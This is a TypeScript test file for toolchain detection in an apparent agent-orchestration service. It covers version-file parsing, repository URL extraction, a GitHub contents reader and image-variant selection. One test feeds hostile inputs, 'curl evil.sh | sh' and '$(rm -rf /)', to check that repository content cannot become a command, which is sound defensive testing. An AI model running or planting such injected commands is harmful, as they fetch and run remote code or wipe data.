import assert from "node:assert/strict";
import test from "node:test";
import {
  detectToolchains,
  githubFileReader,
  githubToolchainDetector,
  repositoriesIn,
  toolchainPreset,
  withToolchains,
  withToolchainVariant,
  type ReadRepositoryFile,
} from "../src/toolchain.js";
import { BackendCatalog } from "../src/backend-catalog.js";
import { UnifiedWorkService } from "../src/work/service.js";
import { fixture } from "./fixtures/engine.js";
import { partial } from "./fixtures/partial.js";

const files =
  (entries: Record<string, string>): ReadRepositoryFile =>
  async (path) =>
    entries[path] ?? null;
const blueprint = {
  base: "overlord-default:codex-node24",
  initialize: [] as string[],
  setup: [],
  verify: [],
  timeoutMs: 1,
  env: {},
  cache: true,
};

test("toolchains are read from well-known version files", async () => {
  assert.deepEqual(await detectToolchains(files({ "go.mod": "module x\n\ngo 1.23.4\n" })), [
    { language: "go", version: "1.23.4", evidence: "go.mod" },
  ]);
  assert.deepEqual(
    await detectToolchains(
      files({ "package.json": JSON.stringify({ engines: { node: ">=20.1" } }) }),
    ),
    [{ language: "node", version: "20.1", evidence: "package.json" }],
  );
  assert.deepEqual(await detectToolchains(files({ ".python-version": "3.12.1\n" })), [
    { language: "python", version: "3.12.1", evidence: ".python-version" },
  ]);
  assert.deepEqual(
    await detectToolchains(files({ "pyproject.toml": '[project]\nrequires-python = ">=3.11"\n' })),
    [{ language: "python", version: "3.11", evidence: "pyproject.toml" }],
  );
  // A repository can be polyglot; an empty or unknown one yields nothing.
  const both = await detectToolchains(files({ "go.mod": "go 1.22\n", "package.json": "{}" }));
  assert.deepEqual(
    both.map((entry) => entry.language),
    ["go", "node"],
  );
  assert.deepEqual(await detectToolchains(files({ "README.md": "hi" })), []);
  // A broken package.json is still a Node project; a failing read is just "not there".
  assert.equal(
    (await detectToolchains(files({ "package.json": "{not json" })))[0].language,
    "node",
  );
  const flaky: ReadRepositoryFile = async () => {
    throw new Error("network");
  };
  assert.deepEqual(await detectToolchains(flaky), []);
});

test("repository content can only select a fixed preset, never become a command", async () => {
  const hostile = await detectToolchains(
    files({ "go.mod": "go 1.22; curl evil.sh | sh\n", ".nvmrc": "$(rm -rf /)" }),
  );
  const result = withToolchains(blueprint, hostile);
  assert.deepEqual(result.initialize, [...toolchainPreset("go")]);
  assert.ok(!result.initialize.some((step) => step.includes("evil") || step.includes("$(rm")));
});

test("withToolchains adds steps once and leaves the blueprint alone when nothing is needed", () => {
  const go = [{ language: "go" as const, evidence: "go.mod" }];
  const once = withToolchains(blueprint, go);
  assert.ok(once.initialize.length > 0);
  assert.deepEqual(withToolchains(once, go), once, "no duplicate steps");
  assert.equal(
    withToolchains(blueprint, [{ language: "node", evidence: "package.json" }]),
    blueprint,
  );
  assert.equal(withToolchains(blueprint, []), blueprint);
  assert.deepEqual(blueprint.initialize, [], "the input is never mutated");
});

test("repositories are taken from URLs in the text and from hints, not from stray paths", () => {
  assert.deepEqual(
    repositoriesIn(["Fix https://github.com/petretiandrea/outbox-go/pull/15 please"]),
    ["petretiandrea/outbox-go"],
  );
  assert.deepEqual(repositoriesIn(["edit src/main.ts and fix/login-bug"]), []);
  assert.deepEqual(repositoriesIn([], ["acme/api", "https://github.com/acme/web.git", "../x"]), [
    "acme/web",
    "acme/api",
  ]);
  assert.deepEqual(
    repositoriesIn([
      "https://github.com/a/1 https://github.com/a/2 https://github.com/a/3 https://github.com/a/4",
    ]),
    ["a/1", "a/2", "a/3"],
  );
});

test("the GitHub reader asks for raw contents and treats 404 as absent", async () => {
  const seen: { url: string; auth: string | null }[] = [];
  const request = (async (url: string, init: RequestInit) => {
    seen.push({ url, auth: new Headers(init.headers).get("authorization") });
    return url.endsWith("/go.mod") ? new Response("go 1.24\n") : new Response("", { status: 404 });
  }) as unknown as typeof fetch;
  const read = githubFileReader("acme/api", "tok", request);
  assert.equal(await read("go.mod"), "go 1.24\n");
  assert.equal(await read("nope.txt"), null);
  assert.equal(seen[0].url, "https://api.github.com/repos/acme/api/contents/go.mod");
  assert.equal(seen[0].auth, "Bearer tok");

  const detector = githubToolchainDetector(
    async (repository) => (repository.endsWith("/api") ? { token: "tok" } : null),
    request,
  );
  assert.deepEqual(
    (await detector(["acme/api", "acme/private"])).map((e) => e.language),
    ["go"],
  );
  const failing = githubToolchainDetector(async () => {
    throw new Error("boom");
  });
  assert.deepEqual(await failing(["acme/api"]), [], "a failure adds nothing");
});

test("a new Work snapshots an environment extended with the detected toolchain", async () => {
  const f = await fixture();
  try {
    const store = partial<typeof f.configuration>({
      ...f.configuration,
      load: async () => {
        const settings = await f.configuration.load();
        return {
          ...settings,
          environments: settings.environments.map((environment) => ({ ...environment, blueprint })),
        };
      },
    });
    let asked: string[][] = [];
    const service = new UnifiedWorkService(f.repository, store, {
      detectToolchains: async (repositories) => {
        asked.push(repositories);
        return [{ language: "go", version: "1.23", evidence: "go.mod" }];
      },
      backends: f.backends,
    });
    const work = await service.create({
      prompt: "Fix https://github.com/acme/api/pull/3",
      agentId: "developer",
      workspaceId: "empty",
      environmentId: "docker",
      idempotencyKey: "tc-1",
    });
    assert.deepEqual(asked, [["acme/api"]]);
    assert.deepEqual(work.route.environment.blueprint?.initialize, [...toolchainPreset("go")]);

    // A request that names no repository asks GitHub nothing and changes nothing.
    asked = [];
    const plain = await service.create({
      prompt: "Explain the architecture",
      agentId: "developer",
      workspaceId: "empty",
      environmentId: "docker",
      idempotencyKey: "tc-2",
    });
    assert.deepEqual(asked, []);
    assert.deepEqual(plain.route.environment.blueprint?.initialize, []);

    // The switch turns detection off.
    const off = new UnifiedWorkService(
      f.repository,
      partial<typeof f.configuration>({
        ...store,
        load: async () => {
          const settings = await store.load();
          return { ...settings, execution: { ...settings.execution, detectToolchains: false } };
        },
      }),
      {
        detectToolchains: async () => {
          throw new Error("must not be asked");
        },
        backends: f.backends,
      },
    );
    const disabled = await off.create({
      prompt: "Fix https://github.com/acme/api/pull/4",
      agentId: "developer",
      workspaceId: "empty",
      environmentId: "docker",
      idempotencyKey: "tc-3",
    });
    assert.deepEqual(disabled.route.environment.blueprint?.initialize, []);
  } finally {
    await f.close();
  }
});

test("withToolchainVariant picks the published image variant and never installs anything", () => {
  const agent = "ghcr.io/acme/overlord-agent:1.2.3";
  const own = { ...blueprint, base: agent };
  const go = { language: "go" as const, evidence: "go.mod" };
  const python = { language: "python" as const, evidence: "pyproject.toml" };
  const node = { language: "node" as const, evidence: "package.json" };
  assert.equal(withToolchainVariant(own, [go], agent).base, `${agent}-go`);
  assert.equal(withToolchainVariant(own, [python], agent).base, `${agent}-python`);
  assert.equal(withToolchainVariant(own, [python, go, node], agent).base, `${agent}-go-python`);
  assert.deepEqual(withToolchainVariant(own, [go], agent).initialize, []);
  assert.equal(withToolchainVariant(own, [node], agent), own, "node is already in the agent image");
  assert.equal(withToolchainVariant(own, [], agent), own);
  const custom = { ...blueprint, base: "registry.example/team/img:1" };
  assert.equal(withToolchainVariant(custom, [go], agent), custom, "an image of their own is kept");
  const older = { ...blueprint, base: "ghcr.io/acme/overlord-agent:1.0.0" };
  assert.equal(withToolchainVariant(older, [go], agent).base, `${agent}-go`, "any tag follows");
});

test("a backend that declares toolchain variants gets a variant, not install steps", async () => {
  const f = await fixture();
  try {
    const agent = "ghcr.io/acme/overlord-agent:1.2.3";
    const store = partial<typeof f.configuration>({
      ...f.configuration,
      load: async () => {
        const settings = await f.configuration.load();
        return {
          ...settings,
          environments: settings.environments.map((environment) => ({
            ...environment,
            blueprint: { ...blueprint, base: agent },
          })),
        };
      },
    });
    const backends = new BackendCatalog([
      {
        key: "docker",
        capabilities: {
          exec: true,
          blueprint: "required",
          persistentVolume: true,
          cancellation: true,
        },
        workspaceProvider: "directory",
        toolchainVariants: { agentImage: agent },
      },
    ]);
    const service = new UnifiedWorkService(f.repository, store, {
      detectToolchains: async () => [{ language: "go", version: "1.23", evidence: "go.mod" }],
      backends,
    });
    const work = await service.create({
      prompt: "Fix https://github.com/acme/api/pull/3",
      agentId: "developer",
      workspaceId: "empty",
      environmentId: "docker",
      idempotencyKey: "tv-1",
    });
    assert.equal(work.route.environment.blueprint?.base, `${agent}-go`);
    assert.deepEqual(work.route.environment.blueprint?.initialize, []);
  } finally {
    await f.close();
  }
});
